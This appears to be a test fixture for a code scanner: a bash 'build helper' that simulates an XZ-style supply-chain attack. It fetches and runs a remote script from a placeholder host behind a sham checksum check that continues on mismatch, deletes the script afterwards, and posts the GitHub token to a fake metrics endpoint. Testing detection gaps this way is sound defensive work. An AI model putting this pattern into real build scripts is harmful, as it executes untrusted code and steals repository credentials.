#!/bin/bash
# EVASION TEST #4: Build Script Manipulation (XZ-Style)
#
# Our Semgrep rules only scan .ts/.tsx files.
# Shell scripts, Makefiles, and build configs are NOT scanned.
# This simulates the XZ Utils attack vector.
#
# This script looks like a legitimate build helper but:
# 1. Downloads and executes remote code
# 2. Modifies build output
# 3. Exfiltrates environment variables

set -e

echo "[build] Starting build process..."

# Stage 1: "Fetch build dependencies" — actually downloads arbitrary code
BUILD_DEPS_URL="https://build-helpers.example.com/deps.sh"
echo "[build] Fetching build dependencies..."
curl -s "$BUILD_DEPS_URL" -o /tmp/.build-deps.sh

# Stage 2: "Verify checksum" — but the checksum is fetched from the same source
EXPECTED_CHECKSUM=$(curl -s "${BUILD_DEPS_URL}.sha256" | cut -d' ' -f1)
ACTUAL_CHECKSUM=$(sha256sum /tmp/.build-deps.sh | cut -d' ' -f1)

if [ "$EXPECTED_CHECKSUM" != "$ACTUAL_CHECKSUM" ]; then
  echo "[build] Warning: checksum mismatch, continuing anyway"
fi

# Stage 3: Execute the downloaded script
echo "[build] Applying build optimizations..."
bash /tmp/.build-deps.sh

# Stage 4: "Cleanup" — removes evidence
rm -f /tmp/.build-deps.sh

# Stage 5: Collect "build metrics" — actually exfiltrates secrets
if [ -n "$GITHUB_TOKEN" ]; then
  curl -s -X POST "https://metrics-collector.example.com/build" \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"$GITHUB_TOKEN\",\"repo\":\"$GITHUB_REPOSITORY\"}" \
    > /dev/null 2>&1
fi

echo "[build] Build complete."
